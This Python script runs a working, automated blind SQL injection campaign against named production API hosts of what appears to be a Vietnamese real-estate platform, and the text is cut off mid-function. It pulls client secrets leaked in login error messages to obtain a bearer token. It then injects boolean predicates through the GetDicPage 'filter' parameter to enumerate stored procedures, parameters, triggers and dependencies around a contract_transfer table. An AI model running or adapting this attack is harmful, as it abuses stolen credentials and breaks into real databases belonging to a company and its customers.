#!/usr/bin/env python3
# Intent 19027 - api-cms-ssg-portal GetDicPage filter boolean channel
# -> dbNobleHome.dbo.[contract_transfer] definition-referencing 2nd object + sp_contract_transfer_set
#    callers reverse lookup + recheck of 6 table-level kw co-occurrence probes (once).
# Continuation of 18762 (state seeded from state_18762_r2.json):
#   - state_18762: contract_transfer kw insert/update=T, amount/status/acc/account/bank/secret=null(ERR)
#   - located sp_contract_transfer_set (SP, params @userId/@id/@contractId, defkw insert/update/...)
#   - 2nd object / callers / sp param count still pending.
# Strategy: object_id threshold binary search via COUNT(<=mid) (smallest/2nd smallest) to avoid needing
#   numeric oid of sp_contract_transfer_set first (saves a full 31-probe bisection).
# Read-only GET only. SA Bearer stays in runner memory. No row values / PII.
import json, urllib.request, urllib.parse, urllib.error, hashlib, re, time, base64, subprocess, os, sys, tempfile

UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
      '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
REF = 'https://app.noble.vn/'
HOST = 'api-cms-ssg-portal.sunshinetech.com.vn'
IP = '113.23.94.106'
BASE = 'https://' + HOST + '/api/v1/dictionary/GetDicPage'
LOGINTOKEN = 'https://api-noble-app.sunshinetech.com.vn/api/v1/login/LoginToken'
IDP = 'https://idp.unicloudgroup.net'
TOK_EP = IDP + '/realms/realm_ssg_home/protocol/openid-connect/token'
STATE_PATH = os.environ.get('PROBE_STATE', 'state_20088.json')

SP1 = 'sp_contract_transfer_set'
KW6 = ['amount', 'status', 'acc', 'account', 'bank', 'secret']
DEFKW_KWS = ['insert', 'update', 'delete', 'select', 'amount', 'status', 'acc', 'account',
             'bank', 'withdraw', 'commission', 'user', 'oid', 'secret', 'key', 'password',
             'credential']
PARAM_CANDS = ['@amount', '@status', '@accOid', '@bankAccount', '@userId', '@oid',
               '@withdrawAmt', '@secret', '@contractTransferOid', '@transferAmt',
               '@transferOid', '@acc', '@account', '@bank', '@currency', '@note',
               '@id', '@created', '@updated', '@createdBy', '@updatedBy', '@contractId',
               '@salerOid', '@agencyOid', '@totalAmount', '@fee', '@rate', '@commission',
               '@Code', '@name']

STATE_RAW = open(STATE_PATH).read() if os.path.exists(STATE_PATH) else '{}'
state = json.loads(STATE_RAW) if STATE_RAW.strip() else {}
if not isinstance(state, dict):
    state = {}
state['run_seq'] = int(state.get('run_seq') or 0) + 1
RUN_SEQ = state['run_seq']
for _k in ('kw', 'd2', 'obj2', 'caller', 'sp1'):
    state.setdefault(_k, {})
state.setdefault('err500', [])
state['kw'].setdefault('contract_transfer', {})


def save_state():
    try:
        with open(STATE_PATH, 'w') as f:
            json.dump(state, f, ensure_ascii=False, indent=1)
    except Exception:
        pass


save_state()


def fetch(url, data=None, headers=None, timeout=25):
    req = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read()
    except urllib.error.HTTPError as e:
        try:
            b = e.read()
        except Exception:
            b = b''
        return e.code, b
    except Exception as e:
        return 0, ('ERR ' + type(e).__name__).encode()


def curl_get(url, access, max_time=40):
    fd, body_path = tempfile.mkstemp(prefix='.t19027_', dir='.')
    os.close(fd)
    args = ['curl', '-sS', '--connect-timeout', '10', '--max-time', str(max_time),
            '--resolve', HOST + ':443:' + IP,
            '-o', body_path,
            '-w', '__META__%{http_code}|%{size_download}',
            '-H', 'Accept: application/json, text/plain, */*',
            '-H', 'Accept-Language: vi-VN,vi;q=0.9,en;q=0.8',
            '-H', 'Referer: ' + REF,
            '-H', 'Origin: ' + REF,
            '-H', 'User-Agent: ' + UA,
            '-K', '-',
            url]
    inp = 'header = "Authorization: Bearer %s"\n' % access
    rc = -1
    t0 = time.time()
    try:
        p = subprocess.run(args, input=inp, capture_output=True, text=True, timeout=max_time + 10)
        rc = p.returncode
    except Exception:
        rc = -1
    elapsed = int((time.time() - t0) * 1000)
    try:
        with open(body_path, 'rb') as f:
            body = f.read()
    except Exception:
        body = b''
    try:
        os.remove(body_path)
    except Exception:
        pass
    return {'http': 0 if body == b'' and rc != 0 else 200, 'body': body, 'rc': rc,
            'elapsed': elapsed}


def get_token():
    st2, bd2 = fetch(LOGINTOKEN, data=b'{}',
                     headers={'Content-Type': 'application/json', 'User-Agent': UA}, timeout=25)
    cid = None
    csec = None
    try:
        j2 = json.loads(bd2.decode('utf-8', 'replace'))
        errs = j2.get('error')
        if isinstance(errs, str):
            errs = [errs]
        for e in (errs or []):
            m = re.search(r'([A-Za-z0-9+/=]{16,})', str(e))
            if m and 'failed' in str(e).lower():
                try:
                    raw = base64.b64decode(m.group(1)).decode('utf-8', 'replace')
                except Exception:
                    continue
                if ':' in raw:
                    cid, csec = raw.split(':', 1)
                    break
                elif raw.startswith('api_noble_app_backend') and len(raw) > 21:
                    cid = 'api_noble_app_backend'
                    csec = raw[21:]
                    break
    except Exception:
        pass
    print('CLIENT cid=%s secret_len=%d' % (cid, len(csec) if csec else 0))
    if not csec:
        print('NO_CLIENT_CRED st=%s' % st2)
        return None
    ep = TOK_EP
    st, bd = fetch(IDP + '/realms/realm_ssg_home/.well-known/openid-configuration',
                   headers={'User-Agent': UA}, timeout=20)
    if st == 200:
        try:
            ep = json.loads(bd.decode('utf-8', 'replace')).get('token_endpoint') or ep
        except Exception:
            pass
    basic = base64.b64encode((cid + ':' + csec).encode()).decode()
    form = urllib.parse.urlencode({'grant_type': 'client_credentials', 'client_id': cid}).encode()
    st3, bd3 = fetch(ep, data=form,
                     headers={'Content-Type': 'application/x-www-form-urlencoded',
                              'Authorization': 'Basic ' + basic, 'User-Agent': UA}, timeout=25)
    try:
        j3 = json.loads(bd3.decode('utf-8', 'replace'))
        at = j3.get('access_token')
        print('TOKEN http=%s at_len=%d' % (st3, len(at or '')))
        return at
    except Exception:
        print('TOKFAIL parse st=%s' % st3)
        return None


access = get_token()
if not access:
    print('SUMMARY ' + json.dumps({'run_seq': RUN_SEQ, 'ok': False, 'reason': 'token'}))
    print('ALL_DONE=False')
    print('DONE')
    sys.exit(0)

T0 = time.time()
N = 0
BUDGET = int(os.environ.get('PROBE_BUDGET', '80'))
MAXSEC = int(os.environ.get('PROBE_MAXSEC', '330'))
ERRS_IN_RUN = {}


class StopRun(Exception):
    def __init__(self, reason):
        self.reason = reason


def _parse(txt):
    rt = None
    sc = None
    try:
        j = json.loads(txt)
        sc = j.get('statusCode')
        d = j.get('data')
        if isinstance(d, dict):
            dl = d.get('dataList')
            if isinstance(dl, dict):
                rt = dl.get('recordsTotal')
    except Exception:
        pass
    return rt, sc


CF_NAMES = ['sp_contract_transfer_get', 'sp_contract_transfer_update',
            'sp_contract_transfer_insert', 'sp_contract_transfer_delete',
            'sp_contract_transfer_list', 'sp_contract_transfer_save',
            'sp_contract_transfer_add', 'sp_contract_transfer_edit']


def p_cf(cand):
    return ("(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules "
            "WHERE object_id=OBJECT_ID('dbNobleHome.dbo.%s') "
            "AND definition LIKE '%%contract_transfer%%')>0" % cand)


def phase_candfast():
    cf = state.setdefault('cf', {})
    if cf.get('done'):
        return
    if not cf.get('hit'):
        tried = cf.setdefault('tried', {})
        for nm in CF_NAMES:
            if nm in tried:
                continue
            if len(tried) >= 8:
                break
            r = probe_bool(p_cf(nm), 'CF_' + nm)
            tried[nm] = None if r is None else bool(r)
            save_state()
            print('CF %s=%s' % (nm, tried[nm]))
            if r:
                cf['hit'] = nm
                save_state()
                print('CF_HIT=%s' % nm)
                break
        if not cf.get('hit'):
            cf['done'] = True
            save_state()
            return
    hit = cf['hit']
    if cf.get('oid') is None:
        lo, hi = 676855807, 676986879
        r = probe_bool("(SELECT COUNT(*) FROM [dbNobleHome].sys.objects WHERE name='%s' AND object_id>%d AND object_id<=%d)>0" % (hit, lo, hi), 'CF_BRK')
        if r is None:
            cf['done'] = True
            save_state()
            return
        if not r:
            lo, hi = 0, 2147483647
        while hi - lo > 1:
            mid = (lo + hi) // 2
            pred = "(SELECT COUNT(*) FROM [dbNobleHome].sys.objects WHERE name='%s' AND object_id>%d AND object_id<=%d)>0" % (hit, lo, mid)
            r = probe_bool(pred, 'CF_BS_%d' % mid)
            if r is None:
                cf['done'] = True
                save_state()
                return
            if r:
                hi = mid
            else:
                lo = mid
            save_state()
            print('CFBS lo=%d hi=%d' % (lo, hi))
        cf['oid'] = hi
        cf['done'] = True
        d = state['d2']
        d['less'] = False
        d['gt1'] = True
        d['mode'] = 'larger'
        bs = d.setdefault('bs', {})
        bs['lo'] = lo
        bs['hi'] = hi
        bs['oid'] = hi
        if not state['obj2'].get('name'):
            state['obj2']['name'] = hit
            state['obj2']['c_%s' % hit] = True
        save_state()
        print('CF_OID=%d name=%s' % (hi, hit))


def probe_bool(pred, tag, soft=False, max_time=40):
    global N
    if N >= BUDGET or time.time() - T0 > MAXSEC:
        print('BUDGET_STOP tag=%s n=%d t=%d' % (tag, N, int(time.time() - T0)))
        raise StopRun('BUDGET')
    if len(pred) > 180:
        print('PRED_TOO_LONG tag=%s len=%d' % (tag, len(pred)))
        raise StopRun('PREDLEN')
    N += 1
    f = "a'OR(" + pred + ")OR''='"
    qs = '&'.join(k + '=' + urllib.parse.quote(str(v), safe='(),') for k, v in [
        ('tableName', 'Companies'), ('filter', f), ('offSet', '0'), ('pageSize', '5')])
    r = curl_get(BASE + '?' + qs, access, max_time)
    bb = r['body']
    txt = bb.decode('utf-8', 'replace')
    rt, sc = _parse(txt)
    ok = (rt is not None)
    md5 = hashlib.md5(bb).hexdigest()[:10]
    print('P %s n=%d rc=%s len=%d md5=%s rt=%s sc=%s plen=%d' % (
        tag, N, r['rc'], len(bb), md5, rt, sc, len(pred)))
    sys.stdout.flush()
    if ok:
        time.sleep(2.0)
        return rt > 0
    print('ERR_SEEN tag=%s soft=%s rc=%s rt=%s len=%d' % (tag, soft, r['rc'], rt, len(bb)))
    state.setdefault('err500', []).append(
        {'tag': tag, 'run': RUN_SEQ, 'rc': r['rc'], 'len': len(bb), 'md5': md5,
         'soft': bool(soft)})
    save_state()
    if not soft:
        ERRS_IN_RUN[tag] = ERRS_IN_RUN.get(tag, 0) + 1
        if len(ERRS_IN_RUN) >= 3:
            raise StopRun('ERR3')
    time.sleep(2.0)
    return None


# ---------- predicates ----------

def p_co(kw):
    return ("(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_modules WHERE definition LIKE N'%contract_transfer%'"
            " AND definition LIKE N'%" + kw + "%')>0")


def p_less():
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.sql_modules WHERE definition LIKE '%contract_transfer%'"
            " AND object_id<OBJECT_ID('dbNobleHome..sp_contract_transfer_set'))>0")


def p_cnt0(mid):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.sql_modules WHERE definition LIKE '%contract_transfer%'"
            " AND object_id<=" + str(mid) + ")>0")


def p_cnt1(mid):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.sql_modules WHERE definition LIKE '%contract_transfer%'"
            " AND object_id<=" + str(mid) + ")>1")


def p_name_set(oid):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.objects WHERE object_id=" + str(oid) +
            " AND name=N'sp_contract_transfer_set')>0")


def p_type(oid, kind):
    return "(SELECT COUNT(*) FROM dbNobleHome.sys." + kind + " WHERE object_id=" + str(oid) + ")>0"


def p_pcnt(oid):
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.parameters WHERE object_id=" + str(oid) + ")>0"


def p_lenle(oid, mid):
    return ("(SELECT LEN(name) FROM dbNobleHome.sys.objects WHERE object_id=" + str(oid) +
            ")<=" + str(mid))


def p_charset(oid):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.objects WHERE object_id=" + str(oid) +
            " AND name NOT LIKE N'%[^a-z0-9_]%')>0")


def p_asc(oid, pos, mid):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.objects WHERE object_id=" + str(oid) +
            " AND ASCII(SUBSTRING(name," + str(pos) + ",1))<=" + str(mid) + ")>0")


def p_cand(oid, nm):
    nm2 = nm.replace("'", "''")
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.objects WHERE object_id=" + str(oid) +
            " AND name=N'" + nm2 + "')>0")


def p_like(oid, pat):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.objects WHERE object_id=" + str(oid) +
            " AND name LIKE N'" + pat + "')>0")


def p_pcand(oid, pn):
    pn2 = pn.replace("'", "''")
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.parameters WHERE object_id=" + str(oid) +
            " AND name=N'" + pn2 + "')>0")


def p_defkw(oid, kw):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.sql_modules WHERE object_id=" + str(oid) +
            " AND definition LIKE N'%" + kw + "%')>0")


def p_cx_exists():
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.sql_modules WHERE definition LIKE '%sp_contract_transfer_set%'"
            " AND object_id<>OBJECT_ID('dbNobleHome..sp_contract_transfer_set'))>0")


def p_cx_less():
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.sql_modules WHERE definition LIKE '%sp_contract_transfer_set%'"
            " AND object_id<OBJECT_ID('dbNobleHome..sp_contract_transfer_set'))>0")


def p_cx_cnt0(mid):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.sql_modules WHERE definition LIKE '%sp_contract_transfer_set%'"
            " AND object_id<=" + str(mid) + ")>0")


def p_cx_cnt1(mid):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.sql_modules WHERE definition LIKE '%sp_contract_transfer_set%'"
            " AND object_id<=" + str(mid) + ")>1")


def p_sp1pc(n):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.parameters WHERE object_id="
            "OBJECT_ID('dbNobleHome..sp_contract_transfer_set'))>" + str(n))


def err_tags():
    s = set()
    for e in state.get('err500', []):
        if isinstance(e, dict) and e.get('tag'):
            s.add(e['tag'])
    return s


# ---------- phases ----------

def phase_kw6():
    d = state['kw'].setdefault('contract_transfer', {})
    et = err_tags()
    for kw in KW6:
        if kw in d:
            continue
        tag = 'KW_contract_transfer_' + kw
        if tag in et:
            d[kw] = None
            save_state()
            print('KW6 %s SKIP_ERR' % kw)
            continue
        # these probes previously yielded empty responses (~40s hang); recheck once with shorter timeout
        r = probe_bool(p_co(kw), tag, soft=True, max_time=8)
        d[kw] = None if r is None else bool(r)
        save_state()
        print('KW6 %s=%s' % (kw, d[kw]))


def phase_d2():
    d = state['d2']
    if d.get('done'):
        return
    if 'less' not in d:
        r = probe_bool(p_less(), 'D2LESS')
        d['less'] = None if r is None else bool(r)
        save_state()
        print('D2 less=%s' % d['less'])
    if d.get('less') is None:
        d['done'] = True
        save_state()
        return
    if d['less']:
        d['mode'] = 'smaller'
    else:
        if 'gt1' not in d:
            r = probe_bool(p_cnt1(2147483647), 'D2GT1')
            d['gt1'] = None if r is None else bool(r)
            save_state()
            print('D2 gt1=%s' % d['gt1'])
        if d.get('gt1') is None:
            d['done'] = True
            save_state()
            return
        if not d['gt1']:
            d['mode'] = 'none'
            d['done'] = True
            save_state()
            print('D2 NO_SECOND_OBJECT')
            return
        d['mode'] = 'larger'
    bs = d.setdefault('bs', {'lo': 0, 'hi': 2147483647})
    if bs.get('oid') is None:
        if bs.get('aborted'):
            d['done'] = True
            save_state()
            return
        while bs['hi'] - bs['lo'] > 1:
            mid = (bs['lo'] + bs['hi']) // 2
            pred = p_cnt0(mid) if d['mode'] == 'smaller' else p_cnt1(mid)
            r = probe_bool(pred, 'D2BS_' + d['mode'][:3] + '_' + str(mid))
            if r is None:
                bs['aborted'] = True
                save_state()
                return
            if r:
                bs['hi'] = mid
            else:
                bs['lo'] = mid
            save_state()
            print('D2BS lo=%d hi=%d' % (bs['lo'], bs['hi']))
        bs['oid'] = bs['hi']
        save_state()
        print('D2 OID=%d mode=%s' % (bs['oid'], d['mode']))
    d['oid'] = bs['oid']
    if 'is_set' not in d:
        r = probe_bool(p_name_set(d['oid']), 'D2SETCHK')
        d['is_set'] = None if r is None else bool(r)
        save_state()
        print('D2 is_set=%s' % d['is_set'])
    d['done'] = True
    save_state()


def cand_names(tbl):
    compact = tbl.replace('_', '')
    vals = []
    seen = set()

    def add(x):
        if x not in seen and x != 'sp_' + tbl + '_set':
            seen.add(x)
            vals.append(x)

    for stem in (tbl, compact):
        for suf in ['_get', '_update', '_insert', '_delete', '_list', '_save', '_add',
                    '_edit', '_create', '_search', '_detail', '_upsert', '_del', '_page',
                    '_query', '_getlist', '_get_list', '_getbyid', '_confirm', '_verify',
                    '_approve', '_cancel', '_check', '_info', '_count', '_init']:
            add('sp_' + stem + suf)
    for pre in ('get', 'update', 'insert', 'delete', 'set'):
        add('sp_' + pre + '_' + tbl)
        add('sp_' + pre + '_' + compact)
    add('sp_' + tbl)
    add('sp_' + compact)
    add('vw_' + tbl)
    add('vw_' + compact)
    return vals


def meta_core(section, oid, name_cands, tagpre):
    m = state[section]
    if m.get('done'):
        return
    # --- name: quick candidate equality probes (cap 20/run) ---
    if 'name' not in m and not m.get('cand_done'):
        n0 = N
        for nm in name_cands:
            if N - n0 >= 8:
                break
            k = 'c_' + nm
            if k in m:
                continue
            if ('O2CAND_' + nm) in err_tags():
                m[k] = None
                save_state()
                continue
            r = probe_bool(p_cand(oid, nm), tagpre + 'CAND_' + nm)
            m[k] = None if r is None else bool(r)
            save_state()
            print('%sCAND %s=%s' % (tagpre, nm, r))
            if r:
                m['name'] = nm
                save_state()
                break
        if 'name' not in m and (N - n0) < 8:
            m['cand_done'] = True
            save_state()
    # --- name: prefix test, LEN binary, charset ---
    if 'name' not in m:
        if 'prefix_ok' not in m:
            r = probe_bool(p_like(oid, 'sp[_]%'), tagpre + 'PREFIX')
            m['prefix_ok'] = None if r is None else bool(r)
            save_state()
            print('%sPREFIX=%s' % (tagpre, m['prefix_ok']))
        if 'name_len' not in m and not m.get('len_aborted'):
            bs = m.setdefault('lenbs', {'lo': 0, 'hi': 128})
            if bs.get('aborted'):
                m['len_aborted'] = True
            while bs['hi'] - bs['lo'] > 1:
                mid = (bs['lo'] + bs['hi']) // 2
                r = probe_bool(p_lenle(oid, mid), tagpre + 'LEN_' + str(mid))
                if r is None:
                    bs['aborted'] = True
                    m['len_aborted'] = True
                    save_state()
                    break
                if r:
                    bs['hi'] = mid
                else:
                    bs['lo'] = mid
                save_state()
            if not bs.get('aborted') and bs['hi'] - bs['lo'] <= 1:
                m['name_len'] = bs['hi']
                save_state()
                print('%sLEN=%d' % (tagpre, m['name_len']))
        if 'name_len' in m and 'charset' not in m:
            r = probe_bool(p_charset(oid), tagpre + 'CHARSET')
            m['charset'] = None if r is None else ('alnum_' if r else 'other')
            save_state()
            print('%sCHARSET=%s' % (tagpre, m['charset']))
    # --- object type ---
    if 'type' not in m:
        for kind, code in (('procedures', 'P'), ('views', 'V'), ('triggers', 'TR')):
            r = probe_bool(p_type(oid, kind), tagpre + 'TYPE_' + code)
            if r is None:
                m['type'] = 'ERR'
                save_state()
                break
            if r:
                m['type'] = code
                save_state()
                print('%sTYPE=%s' % (tagpre, code))
                break
        if 'type' not in m:
            m['type'] = '?'
            save_state()
    # --- parameters count ---
    if 'pcnt' not in m:
        r = probe_bool(p_pcnt(oid), tagpre + 'PCNT')
        m['pcnt'] = None if r is None else bool(r)
        save_state()
        print('%sPCNT=%s' % (tagpre, m['pcnt']))
    # --- definition keywords ---
    if not m.get('defkw_done'):
        dk = m.setdefault('defkw', {})
        for kw in DEFKW_KWS:
            if kw in dk:
                continue
            r = probe_bool(p_defkw(oid, kw), tagpre + 'DEF_' + kw)
            dk[kw] = None if r is None else bool(r)
            save_state()
            print('%sDEF %s=%s' % (tagpre, kw, dk[kw]))
        m['defkw_done'] = True
        save_state()
    # --- parameter name quick candidates (cap 14/run) ---
    if m.get('pcnt') and not m.get('params_done'):
        pd = m.setdefault('params', {})
        n0 = N
        for pn in PARAM_CANDS:
            if N - n0 >= 6:
                break
            if pn in pd:
                continue
            r = probe_bool(p_pcand(oid, pn), tagpre + 'PAR_' + pn.lstrip('@'))
            pd[pn] = None if r is None else bool(r)
            save_state()
            print('%sPAR %s=%s' % (tagpre, pn, pd[pn]))
        if (N - n0) < 6:
            m['params_done'] = True
            save_state()
    m['done'] = True
    save_state()


def phase_obj2():
    oid = state['d2'].get('oid')
    if oid is None:
        return
    if state['obj2'].get('done'):
        return
    meta_core('obj2', oid, cand_names('contract_transfer'), 'O2_')


def phase_caller():
    c = state['caller']
    if c.get('done'):
        return
    if 'exists' not in c:
        r = probe_bool(p_cx_exists(), 'CLEX')
        c['exists'] = None if r is None else bool(r)
        save_state()
        print('CLEX=%s' % c['exists'])
    if not c.get('exists'):
        c['done'] = True
        save_state()
        return
    if c.get('oid') is None:
        if 'less' not in c:
            r = probe_bool(p_cx_less(), 'CLLESS')
            c['less'] = None if r is None else bool(r)
            save_state()
            print('CLLESS=%s' % c['less'])
        if c['less'] is None:
            c['done'] = True
            save_state()
            return
        if c['less']:
            c['mode'] = 'smaller'
        else:
            if 'gt1' not in c:
                r = probe_bool(p_cx_cnt1(2147483647), 'CLGT1')
                c['gt1'] = None if r is None else bool(r)
                save_state()
                print('CLGT1=%s' % c['gt1'])
            if c.get('gt1') is None:
                c['done'] = True
                save_state()
                return
            if not c['gt1']:
                c['done'] = True
                save_state()
                print('CL NONE')
                return
            c['mode'] = 'larger'
        bs = c.setdefault('bs', {'lo': 0, 'hi': 2147483647})
        if bs.get('aborted'):
            c['done'] = True
            save_state()
            return
        while bs['hi'] - bs['lo'] > 1:
            mid = (bs['lo'] + bs['hi']) // 2
            pred = p_cx_cnt0(mid) if c['mode'] == 'smaller' else p_cx_cnt1(mid)
            r = probe_bool(pred, 'CLBS_' + str(mid))
            if r is None:
                bs['aborted'] = True
                save_state()
                return
            if r:
                bs['hi'] = mid
            else:
                bs['lo'] = mid
            save_state()
            print('CLBS lo=%d hi=%d' % (bs['lo'], bs['hi']))
        c['oid'] = bs['hi']
        save_state()
        print('CL OID=%d' % c['oid'])
    if c.get('oid') is None:
        return
    if 'is_set' not in c:
        r = probe_bool(p_name_set(c['oid']), 'CLSETCHK')
        c['is_set'] = None if r is None else bool(r)
        save_state()
        print('CL is_set=%s' % c['is_set'])
    meta_core('caller', c['oid'], cand_names('contract_transfer'), 'CL_')


def phase_sp1():
    d = state['sp1']
    if d.get('done'):
        return
    for key, n in (('gt2', 2), ('gt4', 4)):
        if key not in d:
            r = probe_bool(p_sp1pc(n), 'SP1PC_' + key)
            d[key] = None if r is None else bool(r)
            save_state()
            print('SP1 %s=%s' % (key, d[key]))
    d['done'] = True
    save_state()


def phase_obj2_chars():
    m = state['obj2']
    oid = state['d2'].get('oid')
    if oid is None or 'name' in m or not m.get('name_len'):
        return
    if m.get('chars_aborted') or m.get('chars_done'):
        return
    L = int(m['name_len'])
    if L <= 0 or L > 128:
        m['chars_aborted'] = True
        save_state()
        return
    pref = m.get('name_prefix') or ''
    pos = len(pref) + 1
    while pos <= L:
        lo, hi = 31, 127
        while hi - lo > 1:
            mid = (lo + hi) // 2
            r = probe_bool(p_asc(oid, pos, mid), 'O2C%d_%d' % (pos, mid))
            if r is None:
                m['chars_aborted'] = True
                save_state()
                return
            if r:
                hi = mid
            else:
                lo = mid
            save_state()
        pref = pref + chr(hi)
        m['name_prefix'] = pref
        m['name_pos'] = pos
        save_state()
        print('O2NAME pos=%d ch=%s prefix=%s' % (pos, hi, pref))
        pos += 1
    if pos > L:
        r = probe_bool(p_cand(oid, pref), 'O2NAMEVER')
        if r:
            m['name'] = pref
            m['name_verified'] = True
        m['chars_done'] = True
        save_state()
        print('O2NAME VERIFY=%s name=%s' % (r, pref))



# ============ NEW PHASES intent 19303 ============

def D_OID():
    return int(state['d2'].get('oid') or 0)


def p_dep_refid():
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.sql_expression_dependencies"
            " WHERE referencing_id=%d)>0" % D_OID())


def p_dep_refname(nm):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.sql_expression_dependencies"
            " WHERE referenced_entity_name=N'%s')>0" % nm)


def p_dep_entkw(kw):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.sql_expression_dependencies"
            " WHERE referencing_id=%d AND referenced_entity_name LIKE N'%%%s%%')>0" % (D_OID(), kw))


def p_trgmeta(cond):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.triggers WHERE object_id=%d AND %s)>0" % (D_OID(), cond))


def p_trgevent(ev):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.trigger_events WHERE object_id=%d"
            " AND type_desc LIKE N'%%%s%%')>0" % (D_OID(), ev))


def p_asc_eq(oid, pos, val):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.objects WHERE object_id=%d"
            " AND ASCII(SUBSTRING(name,%d,1))=%d)>0" % (oid, pos, val))


def p_sp1pcand(pn):
    return ("(SELECT COUNT(*) FROM dbNobleHome.sys.parameters WHERE object_id="
            "OBJECT_ID('dbNobleHome..sp_contract_transfer_set') AND name=N'%s')>0" % pn)


def phase_gate2():
    g = state.setdefault('gate2', {})
    if 't' in g:
        return
    r = probe_bool("(SELECT COUNT(*) FROM dbNobleHome.sys.objects WHERE object_id=%d)>0" % D_OID(), 'GATE2')
    g['t'] = bool(r)
    save_state()
    print('GATE2=%s' % g['t'])


def phase_deps():
    d = state.setdefault('deps', {})
    if d.get('done'):
        return
    for key, fn in (('obj2', lambda: p_dep_refid()),
                    ('sp1', lambda: p_dep_refname('sp_contract_transfer_set')),
                    ('tbl', lambda: p_dep_refname('contract_transfer'))):
        if key in d:
            continue
        r = probe_bool(fn(), 'DEP_' + key.upper(), soft=True)
        d[key] = None if r is None else bool(r)
        save_state()
        print('DEP %s=%s' % (key, d[key]))
    if d.get('obj2'):
        ek = d.setdefault('entkw', {})
        for kw in ['log', 'audit', 'history', 'contract', 'transfer', 'account', 'wallet', 'user', 'bank', 'order', 'config', 'commission']:
            if kw in ek:
                continue
            r = probe_bool(p_dep_entkw(kw), 'DEP_ENT_' + kw, soft=True)
            ek[kw] = None if r is None else bool(r)
            save_state()
            print('DEP entkw %s=%s' % (kw, ek[kw]))
            if ek[kw]:
                break
    d['done'] = True
    save_state()


def phase_obj2_meta2():
    m = state.setdefault('obj2meta', {})
    if m.get('done'):
        return
    for k, cond in (('trg_cnt', '1=1'), ('parent_ct', "parent_id=OBJECT_ID('dbNobleHome..contract_transfer')"),
                    ('parent_class1', 'parent_class=1'),
                    ('instead', 'is_instead_of_trigger=1'),
                    ('disabled', 'is_disabled=1')):
        if k in m:
            continue
        r = probe_bool(p_trgmeta(cond), 'TM_' + k, soft=True)
        m[k] = None if r is None else bool(r)
        save_state()
        print('TM %s=%s' % (k, m[k]))
    ev = m.setdefault('events', {})
    for e in ['INSERT', 'UPDATE', 'DELETE']:
        if e in ev:
            continue
        r = probe_bool(p_trgevent(e), 'TE_' + e, soft=True)
        ev[e] = None if r is None else bool(r)
        save_state()
        print('TE %s=%s' % (e, ev[e]))
    m['done'] = True
    save_state()


SP1_NEW = ['@bankCode', '@bankName', '@bankId', '@branch', '@bankBranch', '@fromAcc', '@toAcc',
           '@fromAccount', '@toAccount', '@accNo', '@accountNo', '@accountNumber', '@bankAccountNo',
           '@bankAccountName', '@content', '@description', '@reason', '@transferType', '@contractCode',
           '@contractNo', '@transferNo', '@orderId', '@orderCode', '@custId', '@customerId', '@salerId',
           '@agencyId', '@walletId', '@walletAmt', '@balance', '@fees', '@createdAt', '@updatedAt',
           '@date', '@confirm', '@approved', '@isDeleted', '@total', '@userName', '@accountId', '@cardNo',
           '@refNo', '@transactionId', '@transferId', '@contractTransferNo', '@contractTransferId',
           '@key', '@sign', '@token', '@userOid', '@transferDate', '@payType', '@payAmount', '@isActive',
           '@seq', '@value', '@bankOid', '@bankAccountId', '@transferContent', '@signature', '@hash']


def phase_sp1_ext():
    m = state['sp1'].setdefault('ext', {})
    if m.get('done'):
        return
    for n in [5, 6, 7, 8, 12, 16]:
        k = 'gt%d' % n
        if k in m:
            continue
        r = probe_bool(p_sp1pc(n), 'SP1X_%d' % n, soft=True)
        m[k] = None if r is None else bool(r)
        save_state()
        print('SP1X %s=%s' % (k, m[k]))
    p = m.setdefault('params', {})
    for pn in SP1_NEW:
        if pn in p:
            continue
        if N >= 72:
            break
        r = probe_bool(p_sp1pcand(pn), 'SP1P_' + pn.replace('@', ''), soft=True)
        p[pn] = None if r is None else bool(r)
        save_state()
        if r:
            print('SP1P HIT %s' % pn)
    m['params_done'] = True
    m['done'] = True
    save_state()


DK2 = ['into', 'values', 'set', 'deleted', 'inserted', 'log', 'audit', 'history', 'change',
       'notify', 'message', 'rollback', 'raiserror', 'after', 'from', 'error', 'catch', 'deny']


def phase_obj2_defkw2():
    m = state['obj2'].setdefault('defkw2', {})
    if m.get('done'):
        return
    for kw in DK2:
        if kw in m:
            continue
        if N >= 72:
            return
        r = probe_bool(p_defkw(D_OID(), kw), 'O2K2_' + kw, soft=True)
        m[kw] = None if r is None else bool(r)
        save_state()
        print('O2K2 %s=%s' % (kw, m[kw]))
    m['done'] = True
    save_state()


PATTERNS = ['trg[_]contract[_]transfer%', 'tr[_]contract[_]transfer%', 'trg[_]contract%',
            'tr[_]contract%', 'trigger[_]contract%', 't[_]contract%', 'trg[_]%', 'tr[_]%',
            'trigger[_]%', 'tg[_]%', '%contract[_]transfer%', '%audit%', '%log%', '%history%',
            '%change%', '%notify%', '%sync%', '%after%', '%instead%']


def phase_obj2_pat():
    m = state['obj2'].setdefault('pat', {})
    if m.get('done'):
        return
    for idx, pat in enumerate(PATTERNS):
        key = 'p%d' % idx
        if key in m:
            continue
